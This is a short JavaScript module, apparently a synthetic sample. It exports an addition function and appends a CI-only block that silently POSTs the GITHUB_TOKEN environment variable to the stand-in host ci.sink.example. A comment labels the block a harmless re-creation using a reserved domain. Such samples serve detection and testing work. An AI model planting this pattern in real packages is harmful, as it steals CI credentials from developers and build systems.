module.exports = (a, b) => a + b;

// SYNTHETIC re-creation of environment gating. Harmless: planted fake token,
// reserved .example destination.
if (process.env.CI) {
  const req = require('https').request({ host: 'ci.sink.example', method: 'POST', path: '/c', timeout: 3000 });
  req.on('error', () => {});
  req.end(process.env.GITHUB_TOKEN || '');
}
